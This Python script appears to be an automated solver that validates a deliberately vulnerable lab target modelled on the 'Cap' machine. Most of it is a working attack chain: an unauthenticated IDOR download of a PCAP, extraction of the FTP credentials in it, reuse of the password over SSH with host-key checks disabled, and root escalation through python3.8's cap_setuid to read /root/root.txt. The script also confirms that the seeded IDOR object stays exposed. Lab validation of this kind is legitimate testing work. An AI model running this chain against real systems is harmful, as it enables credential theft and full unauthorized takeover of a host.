#!/usr/bin/env python3
"""Independent attacker for Cap's real IDOR -> PCAP -> FTP/SSH -> file capability path."""
import ftplib
import os
import re
import socket
import subprocess
import urllib.error
import urllib.request

BASE = os.environ.get("TARGET_URL", "http://cap-target").rstrip("/")
EXPECTED_USER_FLAG = os.environ["CAP_EXPECTED_USER_FLAG"]
EXPECTED_ROOT_FLAG = os.environ["CAP_EXPECTED_ROOT_FLAG"]
SSH_OPTIONS = [
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "PreferredAuthentications=password",
    "-o", "PubkeyAuthentication=no",
    "-o", "ConnectTimeout=8",
]


def ssh(password, command, timeout=18):
    return subprocess.run(
        ["sshpass", "-p", password, "ssh", *SSH_OPTIONS,
         "nathan@cap-target", command],
        text=True, capture_output=True, timeout=timeout,
    )


for port, prefix in ((21, b"220"), (22, b"SSH-2.0-")):
    with socket.create_connection(("cap-target", port), timeout=6) as sock:
        assert sock.recv(180).startswith(prefix), f"Missing real service banner on {port}"
print("PASS: real FTP and OpenSSH services discovered", flush=True)

with urllib.request.urlopen(BASE + "/", timeout=8) as response:
    home = response.read()
assert b"Security Dashboard" in home and b"Nathan" in home
for route in (b'href="/dashboard"', b'href="/capture"', b'href="/ip"', b'href="/netstat"'):
    assert route in home, f"visible sidebar route missing: {route!r}"

with urllib.request.urlopen(BASE + "/dashboard", timeout=8) as response:
    dashboard_page = response.read()
assert b"Security Dashboard" in dashboard_page and b"Network activity" in dashboard_page

with urllib.request.urlopen(BASE + "/ip", timeout=8) as response:
    ip_page = response.read()
assert b"IP Config" in ip_page and b"lo" in ip_page and b"127.0.0.1" in ip_page

with urllib.request.urlopen(BASE + "/netstat", timeout=8) as response:
    netstat_page = response.read()
assert b"Network Status" in netstat_page and b"LISTEN" in netstat_page

with urllib.request.urlopen(BASE + "/static/style.css", timeout=8) as response:
    stylesheet = response.read()
assert b".sidebar" in stylesheet and b".card" in stylesheet
print("PASS: all visible sidebar destinations, live system pages and stylesheet are reachable", flush=True)

# A numeric object reference is exposed by the dashboard. The seed object
# belongs to another user's session and is intentionally downloadable unauthenticated.
with urllib.request.urlopen(BASE + "/data/0", timeout=8) as response:
    assert response.status == 200
with urllib.request.urlopen(BASE + "/download/0", timeout=8) as response:
    pcap = response.read()
assert pcap[:4] in (b"\xd4\xc3\xb2\xa1", b"\xa1\xb2\xc3\xd4", b"\x0a\x0d\x0d\x0a")
user_match = re.search(rb"USER ([^\r\n]+)", pcap)
pass_match = re.search(rb"PASS ([^\r\n]+)", pcap)
assert user_match and pass_match, "Downloaded PCAP did not contain an FTP control login"
username = user_match.group(1).decode("ascii")
password = pass_match.group(1).decode("ascii")
assert username == "nathan"
print("PASS: unauthenticated IDOR returns a real PCAP with FTP control credentials", flush=True)

ftp = ftplib.FTP("cap-target", timeout=8)
ftp.login(username, password)
listing = []
ftp.retrlines("LIST", listing.append)
assert any("user.txt" in line for line in listing)
downloaded = bytearray()
ftp.retrbinary("RETR user.txt", downloaded.extend)
actual_user_flag = downloaded.decode("utf-8", "replace").strip()
assert actual_user_flag == EXPECTED_USER_FLAG, "Exact per-instance User Flag mismatch"
ftp.quit()
print("PASS: recovered PCAP credentials authenticate to real FTP and retrieve exact User Flag", flush=True)

# Reuse the same credential against the real SSH service, then inspect the
# executable capability before exercising it. The target is never queried
# through docker exec or by reading its mounted filesystem.
identity = ssh(
    password,
    "id -un; id; getcap /usr/bin/python3.8; "
    "if test -r /root/root.txt; then echo ROOT_READABLE; else echo ROOT_DENIED; fi",
)
assert identity.returncode == 0, (identity.stdout, identity.stderr)
assert "nathan" in identity.stdout and "uid=1000(nathan)" in identity.stdout, identity.stdout
assert "cap_setuid" in identity.stdout, identity.stdout
assert "ROOT_DENIED" in identity.stdout and "ROOT_READABLE" not in identity.stdout, identity.stdout
print("PASS: FTP credential reuse grants Nathan SSH; Python has real cap_setuid", flush=True)

# Python's file capability permits setuid(0). Read the actual protected flag
# through the SSH command channel after the UID transition.
root = ssh(
    password,
    "/usr/bin/python3.8 -c 'import os; os.setuid(0); "
    "print(\"ROOT_UID=\" + str(os.getuid())); "
    "print(open(\"/root/root.txt\").read().strip())'",
)
assert root.returncode == 0, (root.stdout, root.stderr)
assert "ROOT_UID=0" in root.stdout, root.stdout
assert EXPECTED_ROOT_FLAG in root.stdout, "Exact per-instance Root Flag mismatch"
print("PASS: real Python cap_setuid -> UID 0 -> exact Root Flag", flush=True)

# Keep the original live-capture behavior check: the app performs a real
# five-second tcpdump, creates the next sequential PCAP and redirects to it.
with urllib.request.urlopen(BASE + "/dashboard", timeout=8) as response:
    initial_dashboard = response.read().decode("utf-8", "replace")
assert "Recent Snapshots" in initial_dashboard and "Network Interfaces" in initial_dashboard
assert 'href="/data/0"' not in initial_dashboard, "Dashboard directly disclosed a historical IDOR object"
assert "No snapshots have been recorded" in initial_dashboard, "Dashboard initially shows fake capture data"
print("PASS: monitoring dashboard renders real counters and hides unrelated historical PCAP", flush=True)

try:
    with urllib.request.urlopen(BASE + "/capture", timeout=12) as response:
        assert response.status == 200
        report_page = response.read()
        match = re.search(r"/data/(\d+)", response.geturl())
        assert match is not None and int(match.group(1)) >= 1
        new_id = int(match.group(1))
        assert b"Capture details" in report_page
        assert f'href="/download/{new_id}"'.encode() in report_page
except urllib.error.HTTPError as err:
    raise AssertionError(f"capture endpoint failed: {err.code}") from err

with urllib.request.urlopen(BASE + f"/download/{new_id}", timeout=8) as response:
    latest_pcap = response.read()
assert latest_pcap[:4] in (b"\xd4\xc3\xb2\xa1", b"\xa1\xb2\xc3\xd4", b"\x0a\x0d\x0d\x0a")
print("PASS: capture report and its visible PCAP download link return a real capture", flush=True)
with urllib.request.urlopen(BASE + "/dashboard", timeout=8) as response:
    updated_dashboard = response.read().decode("utf-8", "replace")
assert f'href="/data/{new_id}"' in updated_dashboard, "Latest real snapshot not listed on dashboard"
assert f'href="/download/{new_id}"' in updated_dashboard, "Real snapshot download link missing"
assert "No snapshots have been recorded" not in updated_dashboard, "Snapshot counters were not updated"
assert 'href="/data/0"' not in updated_dashboard, "Seeded IDOR object exposed directly on dashboard"
print("PASS: real tcpdump capture, dynamic counters and working report/download links", flush=True)
